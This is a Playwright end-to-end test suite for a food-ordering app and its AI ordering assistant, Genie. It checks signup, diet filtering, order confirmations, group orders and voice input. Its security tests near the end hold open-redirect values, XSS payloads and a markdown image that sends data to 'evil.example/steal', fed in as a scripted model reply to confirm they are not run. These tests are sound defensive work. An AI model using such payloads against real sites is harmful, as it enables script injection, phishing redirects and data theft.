import { expect, test, type Page } from "@playwright/test";

async function join(page: Page, { diet = "Vegetarian", allergy = "Peanuts" as string | null, city = "Bengaluru" } = {}) {
  await page.goto("/signup");
  await page.getByLabel("Name").fill("Asha Rao");
  await page.getByLabel("Email").fill(`e2e-${Date.now()}-${Math.random().toString(36).slice(2)}@example.com`);
  await page.getByLabel("Password", { exact: true }).fill("correct horse");
  await page.getByRole("button", { name: "Create account" }).click();
  await page.getByText(diet, { exact: true }).click();
  await page.getByRole("button", { name: "Next", exact: true }).click();
  if (allergy) await page.getByRole("button", { name: allergy }).click();
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await page.getByLabel("City").selectOption(city);
  await page.getByRole("button", { name: "Next", exact: true }).click();
  await page.getByRole("button", { name: "₹500" }).click();
  await page.getByRole("button", { name: "Start ordering" }).click();
  await expect(page.getByRole("heading", { name: `Eating in ${city}` })).toBeVisible();
}
/** Open a dish's options and pick one by its price, the way a customer reads them. */
const choose = async (page: Page, dish: string, option: RegExp) => { const card = page.getByRole("region", { name: dish, exact: true }); await card.getByRole("button", { name: /^Choose from/ }).click(); await card.getByRole("radio", { name: option }).check({ force: true }); return card; };
const tell = async (page: Page, text: string) => { await page.getByLabel("Message Genie").fill(text); await page.getByRole("button", { name: "Send" }).click(); };

test("order with Genie: ask, change, confirm, track @phone", async ({ page }) => {
  await join(page);
  await page.goto("/genie");
  await tell(page, "something spicy under 300 in 30 minutes, no peanuts");
  const slip = page.getByRole("region", { name: "Order preview" });
  await expect(slip).toBeVisible();
  await tell(page, "ok");
  await expect(page.getByText("I want to be sure before I spend your money")).toBeVisible();
  await tell(page, "yes, place the order");
  const live = page.getByRole("region", { name: /^Order TWG-/ });
  await expect(live.getByRole("heading", { name: "Placed" })).toBeVisible();
  await expect(live.getByRole("heading", { name: "Accepted" })).toBeVisible({ timeout: 30_000 }); // pushed by the simulator
  await live.getByRole("button", { name: "Cancel order" }).click();
  await expect(live.getByRole("heading", { name: "Cancelled" })).toBeVisible();
});

test("the tool trace opens, and a reload keeps the chat", async ({ page }) => {
  await join(page);
  await page.goto("/genie?q=" + encodeURIComponent("masala dosa"));
  await page.getByRole("button", { name: "Send" }).click(); // a link only fills the box
  await page.getByRole("button", { name: /Used \d+ tools/ }).click();
  await expect(page.getByText("search_restaurants", { exact: true })).toBeVisible();
  await expect(page.getByText("Shall I place this order?")).toBeVisible(); // the answer is complete, so it has been saved
  await page.reload();
  await page.getByRole("button", { name: "masala dosa", exact: true }).click();
  await expect(page.getByRole("region", { name: "Order preview" })).toBeVisible();
});

test("order from the menu: unsafe dishes can't be added, checkout, reorder @phone", async ({ page }) => {
  await join(page);
  await page.goto("/restaurants/R001");
  await expect(page.getByRole("heading", { name: "Lemon Rice" })).toHaveCount(0);
  await page.getByRole("button", { name: "Show them" }).click();
  await expect(page.getByRole("region", { name: "Lemon Rice" }).getByText("Not for you").first()).toBeVisible();
  await expect(page.getByRole("button", { name: /Add Lemon Rice/ })).toHaveCount(0);
  await choose(page, "Mysore Masala Dosa", /^Hot, .*rated 4\.1/);
  await page.getByRole("button", { name: "Add Mysore Masala Dosa, ₹343", exact: true }).click();
  await page.getByRole("link", { name: /View cart/ }).click();
  await expect(page.getByText("Every dish checked: Vegetarian, no peanut.")).toBeVisible();
  await page.getByRole("button", { name: "Review order" }).click();
  await page.getByRole("button", { name: "Place order" }).click();
  await expect(page.getByRole("heading", { name: "It's in the kitchen's hands" })).toBeVisible();
  await page.getByRole("link", { name: "Track order" }).click();
  await page.getByRole("button", { name: "Cancel order" }).click();
  await expect(page.getByRole("heading", { name: "Order cancelled" })).toBeVisible();
  await page.goto("/orders");
  await page.getByRole("button", { name: "Order again" }).click();
  await expect(page.getByRole("heading", { name: "Your cart" })).toBeVisible();
});

test("an order over budget needs a second yes at checkout", async ({ page }) => {
  await join(page);
  await page.goto("/restaurants/R001");
  await choose(page, "Mysore Masala Dosa", /^Hot, .*rated 4\.1/);
  await page.getByRole("button", { name: "Add Mysore Masala Dosa, ₹343", exact: true }).click();
  await page.getByRole("button", { name: "One more Mysore Masala Dosa, ₹343", exact: true }).click();
  await page.getByRole("link", { name: /View cart/ }).click();
  await page.getByRole("button", { name: "Review order" }).click();
  await page.getByRole("button", { name: "Place order" }).click();
  await expect(page.getByRole("heading", { name: "One more check" })).toBeVisible();
  await page.getByRole("button", { name: "Yes, place it anyway" }).click();
  await expect(page.getByRole("heading", { name: "It's in the kitchen's hands" })).toBeVisible();
});

test("each option on a menu puts its own dish id in the cart @phone", async ({ page }) => {
  await join(page, { diet: "Everything", allergy: null, city: "Hyderabad" });
  const cart = () => page.evaluate(async () => ((await (await fetch("/api/cart")).json()) as { items: { dish_id: string; quantity: number }[] }).items.map((i) => `${i.dish_id}x${i.quantity}`).sort());
  await page.goto("/restaurants/R016");
  const card = page.getByRole("region", { name: "Prawn Curry", exact: true });
  await expect(page.getByRole("heading", { name: /^Prawn Curry/ })).toHaveCount(1); // one dish, not seven rows
  await card.getByRole("button", { name: "Choose from 7 options for Prawn Curry" }).click();
  await expect(card.getByRole("radio")).toHaveCount(7);
  // Three rows are all "Prawn Curry (Special)" at ₹395. Only their spice, time and rating tell them apart.
  const add = card.getByRole("button", { name: "Add Prawn Curry (Special), ₹395", exact: true });
  await card.getByRole("radio", { name: /^Special, hot, .*rated 3\.9/ }).check({ force: true }); await add.click(); await expect.poll(cart).toEqual(["D0394x1"]);
  await card.getByRole("radio", { name: /^Special, spicy, .*rated 3\.4/ }).check({ force: true }); await add.click(); await expect.poll(cart).toEqual(["D0393x1", "D0394x1"]);
  await card.getByRole("button", { name: "One more Prawn Curry (Special), ₹395" }).click(); await expect.poll(cart).toEqual(["D0393x2", "D0394x1"]);
  await card.getByRole("button", { name: "Hide 7 options for Prawn Curry" }).click();
  await expect(card.getByRole("list", { name: "Prawn Curry in your cart" }).getByRole("listitem")).toHaveCount(2);
  await page.goto("/restaurants/R016#D0390"); // a link to one exact dish opens it, picked
  await expect(page.getByRole("radio", { name: /^Regular, very hot/ })).toBeChecked();
});

test("a favourite can be ordered again from the front page", async ({ page }) => {
  await join(page);
  await page.goto("/restaurants/R001"); await choose(page, "Mysore Masala Dosa", /^Hot, .*rated 4\.1/);
  await page.getByRole("button", { name: "Add Mysore Masala Dosa, ₹343", exact: true }).click();
  await page.getByRole("link", { name: /View cart/ }).click();
  await page.getByRole("button", { name: "Review order" }).click(); await page.getByRole("button", { name: "Place order" }).click();
  await page.getByRole("link", { name: "Back to restaurants" }).click();
  await page.getByRole("button", { name: /^Order Mysore Masala Dosa from .+ again$/ }).click();
  await expect(page).toHaveURL("/cart"); await expect(page.getByRole("region", { name: "Dishes" }).getByText("Mysore Masala Dosa")).toBeVisible();
});

test("a friend adds a dish from a shared link", async ({ page, browser }) => {
  await join(page);
  await page.goto("/restaurants/R001");
  await choose(page, "Mysore Masala Dosa", /^Hot, .*rated 4\.1/);
  await page.getByRole("button", { name: "Add Mysore Masala Dosa, ₹343", exact: true }).click();
  await page.getByRole("link", { name: /View cart/ }).click();
  await page.getByRole("button", { name: "Order with friends" }).click();
  const link = await page.getByLabel("Group order link").inputValue();
  const friend = await (await browser.newContext()).newPage();
  await friend.goto(link);
  await friend.getByLabel("Your name").fill("Ravi");
  await friend.getByRole("button", { name: "See the menu" }).click();
  await choose(friend, "Medu Vada", /^Medium, .*rated 4\.8/);
  await friend.getByRole("button", { name: "Add Medu Vada, ₹286", exact: true }).click();
  await expect(friend.getByText("Ravi added 1")).toBeVisible();
  await expect(page.getByText("Ravi added 1")).toBeVisible();
});

test("log out, and protected pages send you to log in", async ({ page }) => {
  await join(page);
  await page.goto("/profile");
  await page.getByRole("button", { name: "Log out" }).click();
  await expect(page).toHaveURL("/");
  await page.goto("/orders");
  await expect(page).toHaveURL(/\/login\?next=%2Forders/);
});

test("the hero: arrows, keys, dish names and dragging all agree", async ({ page }) => {
  await page.goto("/");
  const dish = (name: string) => expect(page.getByRole("heading", { level: 2, name, exact: true })).toBeVisible();
  await dish("Hyderabadi Biryani");
  await page.getByRole("button", { name: "Next dish" }).click(); await dish("Masala Dosa");
  await page.waitForTimeout(1300); await page.keyboard.press("ArrowRight"); await dish("Paneer Butter Masala");
  await page.getByRole("button", { name: "Show Pav Bhaji" }).click(); await dish("Pav Bhaji");
  await page.waitForTimeout(1300);
  await page.mouse.move(600, 300); await page.mouse.down(); await page.mouse.move(1000, 300, { steps: 12 }); await page.mouse.up(); await dish("Rogan Josh");
  await page.waitForTimeout(1300); await page.getByRole("link", { name: "Order this" }).click();
  await expect(page).toHaveURL(/\/login\?next=%2Fgenie%3Fq%3Drogan/);
});

test("the homepage works without motion or 3D @phone", async ({ browser }) => {
  const page = await (await browser.newContext({ reducedMotion: "reduce" })).newPage();
  await page.addInitScript(() => { const real = HTMLCanvasElement.prototype.getContext; HTMLCanvasElement.prototype.getContext = function (this: HTMLCanvasElement, kind: string, ...rest: unknown[]) { return kind.startsWith("webgl") ? null : (real as (...a: unknown[]) => unknown).call(this, kind, ...rest); } as never; });
  const errors: string[] = []; page.on("pageerror", (e) => errors.push(e.message));
  await page.goto("/");
  await page.getByRole("button", { name: "Next dish" }).click();
  await expect(page.getByRole("heading", { level: 2, name: "Masala Dosa" })).toBeVisible();
  await page.getByRole("heading", { name: "Meet Genie" }).scrollIntoViewIfNeeded();
  await expect(page.getByText("Shall I place this order?")).toBeVisible();
  await expect(page.getByRole("list", { name: "Restaurants" }).getByRole("link").first()).toBeVisible();
  expect(errors).toEqual([]);
});

test("log in and sign up: mistakes are explained, and the password can be shown", async ({ page }) => {
  await page.goto("/login?next=%2Fcart");
  await page.getByRole("button", { name: "Log in" }).click();
  await expect(page.getByText("Enter your email")).toBeVisible();
  await page.getByLabel("Password", { exact: true }).fill("secret");
  await page.getByRole("button", { name: "Show password" }).click();
  await expect(page.getByLabel("Password", { exact: true })).toHaveAttribute("type", "text");
  await page.getByRole("link", { name: "Create an account" }).click();
  await expect(page).toHaveURL(/signup\?next=%2Fcart/);
  await expect(page.getByRole("heading", { name: "Pull up a chair" })).toBeVisible();
});

test("voice: a spoken Hindi order is heard, understood and answered aloud", async ({ page }) => {
  // The browser's own recogniser needs a microphone and a cloud service, so a stand-in plays its part. Everything after it is real.
  await page.addInitScript(() => {
    const w = window as unknown as Record<string, unknown>;
    class Fake { onresult?: (e: unknown) => void; onend?: () => void; lang = ""; start() { setTimeout(() => { this.onresult?.({ results: [Object.assign([{ transcript: this.lang === "hi-IN" ? "मुझे मसाला डोसा चाहिए" : "masala dosa" }], { isFinal: true })] }); this.onend?.(); }, 200); } stop() {} abort() {} }
    w.SpeechRecognition = Fake; w.webkitSpeechRecognition = Fake; w.spoken = [];
    speechSynthesis.speak = (u) => { (w.spoken as string[]).push(u.text); };
  });
  await join(page);
  await page.goto("/genie");
  await page.getByRole("button", { name: /^Voice language: English/ }).click();
  await page.getByRole("button", { name: "Read replies aloud" }).click();
  await page.getByRole("button", { name: "Speak your order" }).click();
  await expect(page.getByLabel("Message Genie").or(page.getByText("मुझे मसाला डोसा चाहिए")).first()).toBeVisible();
  if (await page.getByRole("button", { name: "Send" }).isEnabled()) await page.getByRole("button", { name: "Send" }).click();
  await expect(page.getByRole("region", { name: "Order preview" }).getByText(/Masala Dosa/)).toBeVisible();
  await expect.poll(() => page.evaluate(() => (window as unknown as { spoken: string[] }).spoken.join(" "))).toMatch(/Masala Dosa/);
});

test("security: a link can't make Genie act, only fill the box", async ({ page }) => {
  await join(page); const sent: string[] = []; page.on("request", (r) => { if (r.url().endsWith("/api/genie/chat")) sent.push(r.postData() ?? ""); });
  await page.goto("/genie?q=" + encodeURIComponent("cancel my order")); await expect(page.getByLabel("Message Genie")).toHaveValue("cancel my order");
  await page.waitForTimeout(1500); expect(sent).toEqual([]);
});

test("security: signing in never leads to another site", async ({ page, context }) => {
  await join(page); const me = await (await page.request.get("/api/me")).json();
  for (const next of ["//evil.example", "/\\evil.example", "/\t/evil.example", "/\n/evil.example", "https://evil.example", "javascript:alert(1)"]) {
    await context.clearCookies(); await page.goto("/login?next=" + encodeURIComponent(next));
    await page.getByLabel("Email").fill(me.email); await page.getByLabel("Password", { exact: true }).fill("correct horse"); await page.getByRole("button", { name: "Log in" }).click();
    await expect(page).not.toHaveURL(/\/login/); expect(new URL(page.url()).origin).toBe(new URL(test.info().project.use.baseURL!).origin);
  }
});

test("security: hostile model text is shown as words, never run (scripted reply, no model)", async ({ page }) => {
  await join(page); const evil = '<img src=x onerror="window.hacked=1"><script>window.hacked=1</script> [free food](javascript:window.hacked=1) ![x](https://evil.example/steal?q=1) <a href="https://evil.example">win</a>';
  const outside: string[] = []; page.on("request", (r) => { if (r.url().includes("evil.example")) outside.push(r.url()); }); page.on("dialog", (d) => { outside.push("dialog"); void d.dismiss(); });
  await page.route("**/api/genie/chat", (r) => r.fulfill({ contentType: "text/event-stream", body: [{ type: "engine", engine: "model" }, { type: "text", delta: evil }].map((e) => `data: ${JSON.stringify(e)}\n\n`).join("") }));
  await page.goto("/genie"); await tell(page, "hello");
  await expect(page.getByText("window.hacked=1", { exact: false }).first()).toBeVisible(); expect(await page.evaluate(() => (window as { hacked?: number }).hacked)).toBeUndefined();
  expect(outside).toEqual([]); await expect(page.locator('a[href*="evil.example"], a[href^="javascript"], img[src*="evil.example"], img[src="x"]')).toHaveCount(0);
});

test("a substitute dish needs one yes for the dish and another for the order @phone", async ({ page }) => {
  await join(page, { diet: "Everything", allergy: null, city: "Pune" }); await page.goto("/genie");
  const slip = page.getByRole("region", { name: "Order preview" }), order = page.getByRole("region", { name: /^Order TWG-/ });
  await tell(page, "chicken biryani"); await expect(page.getByText(/instead/).first()).toBeVisible(); await expect(slip).toHaveCount(0);
  await tell(page, "yes"); await expect(slip).toBeVisible(); await expect(slip).toContainText(/₹[\d,]+/); await expect(slip).toContainText(/\d+ minutes/); await expect(order).toHaveCount(0);
  await slip.getByRole("button", { name: "Yes, place it" }).click(); await expect(order).toBeVisible();
});

test("a reply that broke off is taken back on screen (scripted reply, no model)", async ({ page }) => {
  await join(page);
  await page.route("**/api/genie/chat", (r) => r.fulfill({ contentType: "text/event-stream", body: [{ type: "text", delta: "Half a sente" }, { type: "retract", cards: true }, { type: "text", delta: "The whole answer." }, { type: "done", conversation_id: "00000000-0000-4000-8000-000000000000", usage: { tool_calls: 0, input_tokens: 0, output_tokens: 0, cost_usd: null, latency_ms: 1 } }].map((e) => `data: ${JSON.stringify(e)}\n\n`).join("") }));
  await page.goto("/genie"); await tell(page, "hello"); await expect(page.getByText("The whole answer.").first()).toBeVisible(); await expect(page.getByText("Half a sente")).toHaveCount(0);
});
